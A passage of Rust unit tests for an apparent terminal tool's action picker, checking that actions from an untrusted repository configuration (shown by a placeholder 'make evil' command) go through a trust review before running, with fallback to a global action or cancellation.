            assert_eq!(seen.borrow().len(), 1);
            // An action of another session is not stopped from here.
            app.action_picker.action_index = 0;
            app.panes.action.session_id = Some("other".to_owned());
            handle_pick_action(&mut app, &Input::text("x"));
            handle_pick_action(&mut app, &Input::text("x"));
            assert_eq!(seen.borrow().len(), 1);
        });
    }

    #[test]
    fn a_failed_stop_reports() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let _seen = connect(&mut app, |_| Err("could not stop".to_owned()));
            open_with(&mut app, trusted(), Some("a"));
            app.panes.action = serde_json::from_value(action_record(true)).unwrap_or_default();
            handle_pick_action(&mut app, &Input::text("x"));
            handle_pick_action(&mut app, &Input::text("x"));
            settle(&mut app, &mut rx).await;
            assert_eq!(app.messages.error.as_deref(), Some("could not stop"));
            assert!(!app.messages.busy);
        });
    }

    fn untrusted_daemon(message: &Value) -> Result<Value, String> {
        match message["type"].as_str() {
            Some("project-info") => Ok(project_info(
                json!({"actions": {"build": "make evil"}}),
                json!({"actions": {"build": "make build"}}),
                false,
                true,
            )),
            Some("run-action") => Ok(action_record(true)),
            other => Err(format!("unexpected {other:?}")),
        }
    }

    fn untrusted_with_fallback() -> ProjectInfo {
        project(
            json!({"actions": {"build": "make evil"}}),
            json!({"actions": {"build": "make build"}}),
            false,
            true,
        )
    }

    #[test]
    fn an_untrusted_action_is_reviewed_first_and_esc_returns_to_the_list() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, untrusted_daemon);
            open_with(&mut app, untrusted_with_fallback(), Some("a"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::ReviewProject);
            let review = app.review.review.clone().unwrap_or_else(|| panic!("no review"));
            assert_eq!(review.cwd, "/repo");
            assert_eq!(
                review.purpose.as_deref(),
                Some("About to run the repository action build: make evil")
            );
            let labels = review.labels.unwrap_or_default();
            assert_eq!(labels.enter.map(|part| part.text).as_deref(), Some("enter trust & run"));
            assert_eq!(
                labels.skip.map(|part| part.text).as_deref(),
                Some("s run the global build instead")
            );
            assert!(matches!(review.skip, ReviewSkip::Run(_)));
            // Nothing ran yet.
            assert!(seen.borrow().iter().all(|message| message["type"] != "run-action"));
            crate::app::modes::review::handle_review_project(&mut app, &pressed(|key| key.escape = true));
            assert_eq!(app.mode, Mode::PickAction);
            assert!(app.review.review.is_none());
        });
    }

    #[test]
    fn s_on_the_review_runs_the_global_action_anyway_back_on_the_list() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, untrusted_daemon);
            open_with(&mut app, untrusted_with_fallback(), Some("a"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            crate::app::modes::review::handle_review_project(&mut app, &Input::text("s"));
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::PickAction);
            assert!(app.panes.action.live);
            let ran: Vec<Value> = seen
                .borrow()
                .iter()
                .filter(|message| message["type"] == "run-action")
                .cloned()
                .collect();
            assert_eq!(ran.len(), 1);
            assert_eq!(ran[0]["action"], "build");
        });
    }

    #[test]
    fn s_cancels_the_run_when_there_is_no_global_action_to_fall_back_to() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, |message| match message["type"].as_str() {
                Some("project-info") => Ok(project_info(
                    json!({"actions": {"test": "echo tests-ok"}}),
                    json!({}),
                    false,
                    true,
                )),
                _ => Ok(action_record(true)),
            });
            open_with(&mut app, untrusted(), Some("a"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            let review = app.review.review.clone().unwrap_or_else(|| panic!("no review"));
            assert!(matches!(review.skip, ReviewSkip::Cancel));
            assert_eq!(
                review
                    .labels
                    .and_then(|labels| labels.skip)
                    .map(|part| part.text)
                    .as_deref(),
                Some("s cancel this run")
            );
            crate::app::modes::review::handle_review_project(&mut app, &Input::text("s"));
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::PickAction);
            assert!(seen.borrow().iter().all(|message| message["type"] != "run-action"));
        });
    }

    #[test]
    fn enter_on_the_trust_review_runs_the_action_with_the_trusted_config() {
        local(async {
            let (mut app, mut rx) = picker_app();
            let seen = connect(&mut app, |message| match message["type"].as_str() {
                Some("project-info") => Ok(project_info(
                    json!({"actions": {"build": "make evil"}}),
                    json!({}),
                    false,
                    true,
                )),
                Some("trust-project") => Ok(project_info(
                    json!({"actions": {"build": "make evil"}}),
                    json!({"actions": {"build": "make evil"}}),
                    true,
                    false,
                )),
                _ => Ok(action_record(true)),
            });
            let project = project(json!({"actions": {"build": "make evil"}}), json!({}), false, true);
            open_with(&mut app, project, Some("a"));
            handle_pick_action(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            assert_eq!(app.mode, Mode::ReviewProject);
            crate::app::modes::review::handle_review_project(&mut app, &enter());
            settle(&mut app, &mut rx).await;
            let types: Vec<String> = seen
                .borrow()
                .iter()
                .map(|message| message["type"].as_str().unwrap_or_default().to_owned())
                .collect();
            assert_eq!(types, ["project-info", "trust-project", "run-action"]);
            assert_eq!(
                app.messages.status_message.as_deref(),
                Some("Repository configuration trusted")
            );
            assert_eq!(app.mode, Mode::PickAction);
        });
    }
}
